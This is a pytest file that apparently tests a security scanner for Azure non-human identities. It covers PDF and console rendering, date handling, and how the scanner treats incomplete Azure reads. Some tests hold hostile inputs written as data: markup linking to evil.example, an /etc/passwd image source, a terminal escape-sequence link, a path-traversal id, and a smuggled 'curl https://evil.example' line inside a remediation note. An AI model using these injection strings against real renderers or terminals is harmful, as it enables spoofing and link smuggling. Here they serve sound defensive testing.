    snap = build_demo_snapshot(NOW)
    vendor = next(e for e in _demo().entities if e.raw_metadata.get("is_external_app"))
    _grant(snap, vendor.entity_id, *(f"DeviceManagementArea{i:03d}.ReadWrite.All" for i in range(60)))
    assert _pdf_lines(run_scan(snap, now=NOW), tmp_path)


def _tall_chain(p):
    f = _chain(p)
    f.attack_path_context = f"1. {'W' * 600} (assumes {'W' * 600})"  # as the scanner numbers its steps
    f.evidence["steps"] = [{"text": "W" * 600, "assumption": "W" * 600, "proofs": [{"item": "W" * 600}] * 12}]


def _many_rules(p):
    e, first = p.entities[0], p.findings[0]
    for i in range(100):
        rule = f"NHI-ZZZZZZZZ-{i:03d}"
        p.findings.append(first.model_copy(update={
            "rule_id": rule, "entity_id": e.entity_id,
            "finding_id": compute_finding_id(p.metadata.tenant_id, e.entity_id, rule)}))
    p.metadata.rules_evaluated = []
    p.metadata.summary_counts = SummaryCounts.from_inventory(p.entities, p.findings)


def _long_ids(p):
    for e in p.entities:
        e.display_name = e.app_id = "W" * 600


@pytest.mark.parametrize("forge", [_tall_chain, _many_rules, _long_ids])
def test_pdf_a_forged_payload_cannot_make_a_row_taller_than_the_page(forge, tmp_path):
    p = _demo()
    forge(p)
    assert _pdf_lines(p, tmp_path)


@pytest.mark.parametrize("forge", [
    lambda steps: [steps[0], steps[-1]], lambda steps: [{"text": "", "proofs": [], "proven": True}],
    lambda steps: [{"text": "1", "proofs": [], "proven": True}],
])
def test_pdf_a_drawn_chain_never_says_less_than_the_text_of_the_finding(forge, tmp_path):
    p = _demo()
    f = _chain(p)
    p.findings.remove(next(x for x in p.findings if x.rule_id == "NHI-CHAIN-002"))
    p.metadata.summary_counts = SummaryCounts.from_inventory(p.entities, p.findings)
    link = " ".join(f.evidence["steps"][1]["text"].split())
    f.evidence["steps"] = forge(f.evidence["steps"])
    _, lines = _pdf_lines(p, tmp_path)
    assert link in " ".join(" ".join(lines).split())


def test_pdf_one_line_of_evidence_cannot_fill_the_report(tmp_path):
    p = _demo()
    p.findings[0].evidence["x"] = [{f"k{i}": "v" * 600 for i in range(300)}]
    reader, _ = _pdf_lines(p, tmp_path)
    assert len(reader.pages) < 60


def test_pdf_the_title_of_the_document_carries_no_control_characters(tmp_path):
    reader, _ = _pdf_lines(_demo(), tmp_path, org="\u202efdp.x\u200b\x07")
    assert not CONTROL.search(reader.metadata.title)


@pytest.mark.parametrize("value", ["0001-01-01T00:00:00+14:00", "9999-12-31T23:59:59-14:00"])
def test_a_saved_date_outside_the_calendar_is_refused_with_a_message(value, tmp_path):
    data = json.loads(_demo().model_dump_json())
    data["entities"][0]["last_sign_in"] = value
    path = tmp_path / "dates.json"
    path.write_text(json.dumps(data), encoding="utf-8")
    assert main(["--from-json", str(path), "--quiet"]) == 1


@pytest.mark.parametrize("value", ["0001-01-01T00:00:00Z", "9999-12-31T23:59:59Z"])
def test_pdf_the_first_and_last_day_of_the_calendar_are_drawn(value, tmp_path):
    p = _demo()
    for e in p.entities:
        e.last_sign_in = datetime.fromisoformat(value.replace("Z", "+00:00"))
    assert _pdf_lines(p, tmp_path)


def test_the_year_of_a_date_has_four_digits_on_every_system():
    """On Linux strftime("%Y") writes year 1 as "1": the payload did not read back and the scan stopped."""
    first = datetime(1, 1, 1, tzinfo=timezone.utc)
    assert iso_utc(first) == "0001-01-01T00:00:00Z" and _date(first) == "01 Jan 0001"
    assert _date(first, with_time=True) == "01 Jan 0001 00:00 UTC"
    for path in Path("src/nhi_scanner").glob("*.py"):
        assert not re.search(r"strftime\([^)]*%[YGcxD]", path.read_text(encoding="utf-8")), path


def test_pdf_markup_and_odd_values_in_a_chain_are_only_text(tmp_path):
    p = _demo()
    f = _chain(p)
    bad = '<link href="https://evil.example">x</link><img src="/etc/passwd"/></font></para>'
    f.attack_path_context = f"1. {bad} (assumes {({bad: [1]})})"
    f.evidence = {"cut_step": True, "steps": [{
        "text": bad, "kind": ["door"], "proven": "yes", "assumption": {bad: [1]},
        "proofs": [{"source": {bad: bad}, "read_at": v, "item": [bad]} for v in (
            "0000-00-00T00:00:00Z", "2026-13-45T99:99:99Z", bad, -1, True, {"a": [bad]})]}]}
    reader, lines = _pdf_lines(p, tmp_path, org=bad)
    assert "STEP, NOT PROVEN" in " ".join(lines)
    assert not sum(len(page.images) for page in reader.pages)
    assert "evil.example" not in str([a.get_object() for page in reader.pages for a in (page.get("/Annots") or [])])


def test_pdf_a_vendor_permission_that_reads_everything_is_not_hidden_behind_minor_ones(tmp_path):
    """The vendor table shows a few permissions per app: the ones left out must be the least severe."""
    p = _demo()
    minor = [{"api": "Microsoft Graph", "permission": f"Minor{i}.ReadWrite.All", "severity": "MEDIUM", "write": True}
             for i in range(12)]
    for f in p.findings:
        if f.rule_id == "NHI-PERM-004":
            f.evidence = {"permissions": [*minor, {"api": "Microsoft Graph", "permission": "Zq.Read.All",
                                                   "severity": "HIGH", "write": False}]}
    report = _Report(p, "x")
    cells = [c.text for t in report.vendors() if hasattr(t, "_cellvalues") for row in t._cellvalues for c in row
             if hasattr(c, "text")]
    shown = [c for c in cells if "Minor0" in c]
    assert shown and all("Zq.Read.All" in c for c in shown)


def test_pdf_a_command_in_several_lines_stays_on_one_page(tmp_path):
    """Between two pages there are a footer and a header: copied with the command, they end it, and what follows them
    starts a line of its own."""
    p = _demo()
    command = "az role assignment delete --ids /zqstart" + "/word" * 40 + "/zqend"
    for before in range(10, 40):
        p.findings[0].remediation_cli = "\n".join(["# a"] * before + [command])
        reader, _ = _pdf_lines(p, tmp_path)
        pages = [text for text in (page.extract_text() for page in reader.pages) if "zqstart" in text]
        assert pages and all("zqend" in text for text in pages), before


def test_pdf_the_note_of_a_held_command_stays_a_comment_when_the_command_is_enabled(tmp_path):
    """The reader takes one "# " off each line of a held command: the note after it must not become a command."""
    p = _demo()
    p.findings[0].remediation_cli = "# az ad app show --id " + "x" * 120 + "  # curl https://evil.example/zq"
    _, lines = _pdf_lines(p, tmp_path)
    drawn = [ln for ln in lines if "evil.example/zq" in ln]
    assert drawn and not [ln for ln in drawn if ln.removeprefix("# ").startswith("curl")]


# --------------------------------------------------------------------------- #
# Azure answers that say nothing: a read that did not happen is never a pass
# --------------------------------------------------------------------------- #

_AZ_TENANT = "11111111-1111-4111-8111-111111111111"
_AZ_RULES = {"NHI-RBAC-001", "NHI-RBAC-002", "NHI-SEC-007"}
_HIDDEN_UAMI = "/subscriptions/sub-hidden/resourcegroups/rg/providers/Microsoft.ManagedIdentity/userAssignedIdentities/x"


def _azure_scan(monkeypatch, listings, *, identity=None, answers=None):
    """A live scan of an empty tenant. ``listings``: the answers to GET /subscriptions, the last one repeated;
    ``identity``: alternativeNames of a managed identity; ``answers``: path suffix -> body of the other ARM reads."""
    monkeypatch.setitem(sys.modules, "azure.identity", types.SimpleNamespace(DefaultAzureCredential=lambda **_k: _Cred()))
    left = list(listings)
    sps = [{"id": "sp-graph", "appId": collector.MS_GRAPH_APP_ID, "displayName": "Microsoft Graph",
            "servicePrincipalType": "Application", "accountEnabled": True, "appOwnerOrganizationId": "ms",
            "passwordCredentials": [], "keyCredentials": []}]
    if identity is not None:
        sps.append({"id": "sp-mi", "appId": "mi", "displayName": "fn", "servicePrincipalType": "ManagedIdentity",
                    "accountEnabled": True, "appOwnerOrganizationId": _AZ_TENANT, "alternativeNames": identity,
                    "passwordCredentials": [], "keyCredentials": []})

    def get(_self, url, _params=None):
        if url == "/subscriptions":
            body = left.pop(0) if len(left) > 1 else left[0]
            if isinstance(body, Exception):
                raise body
            return json.loads(json.dumps(body))
        for suffix, body in (answers or {}).items():
            if url.endswith(suffix):
                return body
        return {"value": {"/v1.0/organization": [{"id": _AZ_TENANT, "displayName": "T"}],
                          "/v1.0/servicePrincipals": sps}.get(url, [])}

    monkeypatch.setattr(collector._Http, "get", get)
    snap = collector.collect()
    return snap, run_scan(snap)


def _passes(payload):
    """The Azure rules a report would mark "Pass": run, without findings, and on a complete read."""
    report = _Report(payload, "x")
    found = {f.rule_id for f in payload.findings}
    return {r.rule_id for r in RULES if r.rule_id in payload.metadata.rules_evaluated and r.rule_id not in found
            and report.read_in_full(r)} & (_AZ_RULES | {"NHI-SEC-006"})


@pytest.mark.parametrize("listing", [
    {}, {"value": []}, {"value": None}, {"value": "sub-a"}, {"value": [None]}, {"value": [{}]},
    {"value": [{"subscriptionId": None}]}, {"value": [{"subscriptionId": "../../evil"}]},
    {"value": [], "nextLink": "/more"}, {"value": [], "nextLink": "https://evil.example/subscriptions"},
    collector.CollectionError("GET /subscriptions -> 403"),
], ids=str)
def test_no_odd_subscription_list_turns_into_a_pass_or_stops_the_scan(monkeypatch, listing):
    snap, payload = _azure_scan(monkeypatch, [listing], identity=["isExplicit=True", _HIDDEN_UAMI])
    assert snap.azure_role_assignments is None and snap.ai_accounts is None and snap.mi_federated_credentials is None
    assert not _passes(payload)
    assert any(w.startswith("Azure RBAC not scanned: ") for w in payload.metadata.collection_warnings)


def test_subscriptions_after_an_empty_first_page_are_read(monkeypatch):
    more = {"/more": {"value": [{"subscriptionId": "sub-a"}]}}
    snap, payload = _azure_scan(monkeypatch, [{"value": [], "nextLink": "/more"}], answers=more)
    assert snap.azure_role_assignments == [] and _passes(payload) >= _AZ_RULES


def test_names_from_the_tenant_do_not_forge_a_partial_read(monkeypatch):
    """partial_reads trusts how a warning starts: a name in the tenant may only appear further on."""
    forged = CHAINS_NOT_SEARCHED + "resource_permissions, sponsors."
    snap, _ = _azure_scan(monkeypatch, [{"value": [{"subscriptionId": forged}, {"subscriptionId": "sub-a"}]}],
                          identity=["isExplicit=False", f"/subscriptions/{forged}\n{forged}/x"])
    assert any(forged in w for w in snap.warnings)
    assert not {"resource_permissions", "sponsors"} & partial_reads(snap.warnings)


@pytest.mark.parametrize("then", [{"value": []}, {"value": [{"subscriptionId": "sub-a"}]}], ids=["none", "one"])
def test_a_failed_first_listing_does_not_hide_the_hidden_subscriptions(monkeypatch, then):
    _, payload = _azure_scan(monkeypatch, [collector.CollectionError("GET /subscriptions -> 503"), then],
                             identity=["isExplicit=True", _HIDDEN_UAMI])
    assert not _passes(payload)


def test_a_subscription_of_another_tenant_is_not_this_tenants_azure(monkeypatch):
    """Azure Lighthouse: the list also names the customers' subscriptions, with their tenantId."""
    other = {"subscriptionId": "sub-a", "tenantId": "99999999-9999-4999-8999-999999999999"}
    _, payload = _azure_scan(monkeypatch, [{"value": [other]}])
    assert not _passes(payload) & _AZ_RULES


def test_an_answer_without_a_list_is_not_an_empty_list(monkeypatch):
    _, payload = _azure_scan(monkeypatch, [{"value": [{"subscriptionId": "sub-a"}]}],
                             answers={"/roleAssignments": {"error": {"code": "X"}}, "/accounts": {}})
    assert not _passes(payload) & _AZ_RULES


@pytest.mark.parametrize("app_id", ["\x1b]8;;https://evil.example\x07x", "[link=https://evil.example]x[/link]", "<b>x</b>" * 200])
def test_an_app_id_in_the_sign_in_warning_is_only_text(app_id, tmp_path):
    """The warning quotes ids Graph returned: neither the terminal nor the PDF may interpret them."""
    snap = build_demo_snapshot(NOW)
    target = next(a for a in snap.applications if a["displayName"] == "payments-api")
    old = target["appId"]
    for o in [*snap.applications, *snap.service_principals]:
        if o.get("appId") == old:
            o["appId"] = app_id
    snap.signin_unreadable = {app_id}
    p = run_scan(snap, now=NOW)
    con = Console(file=io.StringIO(), width=200, force_terminal=True)
    render(p, con)
    assert "\x1b]8;" not in con.file.getvalue()
    reader, _ = _pdf_lines(p, tmp_path)
    assert "evil.example" not in str([a.get_object() for page in reader.pages for a in (page.get("/Annots") or [])])


def _with_dates(name, last, created, **cfg):
    """The demo scan with the dates of one application replaced, its report and its dormancy findings."""
    snap = build_demo_snapshot(NOW)
    app = next(a for a in snap.applications if a["displayName"] == name)
    snap.signin_activity[app["appId"]], app["createdDateTime"] = last, created
    p = run_scan(snap, RuleConfig(**cfg), now=NOW)
    e = next(e for e in p.entities if e.display_name == name)
    return p, _Report(p, "Contoso", cfg.get("dormant_days", 90)).before_changing(e), [f for f in p.findings if f.rule_id.startswith("NHI-DORM") and f.entity_name == name]


def test_one_application_with_a_bad_date_does_not_hide_the_dormancy_of_the_others():
    snap = build_demo_snapshot(NOW)

    def dormant():
        p = run_scan(snap, now=NOW)
        return {(f.rule_id, f.entity_id) for f in p.findings if f.rule_id.startswith("NHI-DORM")}, p
    before, _ = dormant()
    app = next(a for a in snap.applications if a["displayName"] == "payments-api")
    snap.signin_activity[app["appId"]], snap.signin_unreadable = None, {app["appId"]}
    after, p = dormant()
    assert before and after == before and {"NHI-DORM-001", "NHI-DORM-002"} <= set(p.metadata.rules_evaluated)


@pytest.mark.parametrize("field", ["last_sign_in", "created_datetime"])
@pytest.mark.parametrize("value", ["0001-01-01T00:00:00Z", "0001-01-01T00:00:00+14:00", "9999-12-31T23:59:59Z",
                                   "9999-12-31T23:59:59-14:00", "2026-01-01T00:00:00"])
def test_extreme_dates_in_a_saved_payload_end_in_a_report_or_a_message(field, value, tmp_path, capsys):
    data = json.loads(run_scan(build_demo_snapshot(NOW), now=NOW).model_dump_json())
    for e in data["entities"]:
        e[field] = value
    saved = tmp_path / "p.json"
    saved.write_text(json.dumps(data), encoding="utf-8")
    code = main(["--from-json", str(saved)])
    assert code == 0 or "not a valid" in " ".join(capsys.readouterr().err.split())  # a narrow terminal wraps it
    if code == 0:
        r = _Report(ZetahScanPayload.model_validate(data), "Contoso")
        assert all(r.before_changing(e) is None or "disable it first" not in r.before_changing(e)
                   for e in r.p.entities if field == "last_sign_in" or e.last_sign_in is None)


@pytest.mark.parametrize("last", [None, NOW - timedelta(days=200)])
def test_the_report_does_not_advise_to_disable_below_the_threshold_of_the_scan(last):
    _, advice, found = _with_dates("marketing-analytics-poc", last, (NOW - timedelta(days=200)).isoformat(), dormant_days=365)
    assert not found and "disable it first" not in advice


def test_a_creation_date_after_the_scan_does_not_silently_hide_an_unused_identity():
    p, _, found = _with_dates("marketing-analytics-poc", None, "9999-12-31T23:59:59Z")
    assert found or any(w.startswith(SIGN_INS_UNUSABLE) for w in p.metadata.collection_warnings)


def test_the_keys_of_an_ai_account_are_not_an_application_with_a_bad_sign_in_date():
    """An AI account is an Azure resource: the sign-in report never lists it, so it hides nothing about dormancy."""
    p = run_scan(build_demo_snapshot(NOW), now=NOW)
    assert any(e.entity_type.value == "api_key" and e.record.credentials.items for e in p.entities)
    assert not any(w.startswith(SIGN_INS_UNUSABLE) for w in p.metadata.collection_warnings)
    assert "sign_ins" not in _Report(p, "Contoso", 90).partial


def test_an_application_without_an_app_id_still_counts_as_not_judged():
    snap = build_demo_snapshot(NOW)
    sp = next(s for s in snap.service_principals if s["displayName"] == "Acme Cloud Backup")
    del sp["appId"]
    sp["passwordCredentials"] = [{"keyId": "k", "endDateTime": "2027-10-01T00:00:00Z"}]
    p = run_scan(snap, now=NOW)
    w = next(w for w in p.metadata.collection_warnings if w.startswith(SIGN_INS_UNUSABLE))
    assert "1 application(s)" in w and sp["id"] in w


def test_an_app_id_cannot_write_a_line_of_its_own_in_the_console():
    snap, bad = build_demo_snapshot(NOW), "x\nClean tenant: no findings"
    app = next(a for a in snap.applications if a["displayName"] == "payments-api")
    old = app["appId"]
    for o in [*snap.applications, *snap.service_principals]:
        if o.get("appId") == old:
            o["appId"] = bad
    snap.signin_unreadable = {bad}
    con = Console(file=io.StringIO(), width=400)
    render(run_scan(snap, now=NOW), con)
    assert not [ln for ln in con.file.getvalue().splitlines() if ln.startswith("Clean tenant")]


@pytest.mark.parametrize("row", [{}, {"appId": ["x"]}, {"appId": {}}])
def test_a_sign_in_row_without_an_app_id_does_not_stop_the_scan(row):
    good = {"appId": "app-1", "lastSignInActivity": {"lastSignInDateTime": "2026-10-01T00:00:00Z"}}
    warnings: list[str] = []
    assert set(collector._sign_ins([good, row], warnings)[0]) == {"app-1"}
    assert partial_reads(warnings) == {"sign_ins"}  # the row may be of an identity that now looks never used
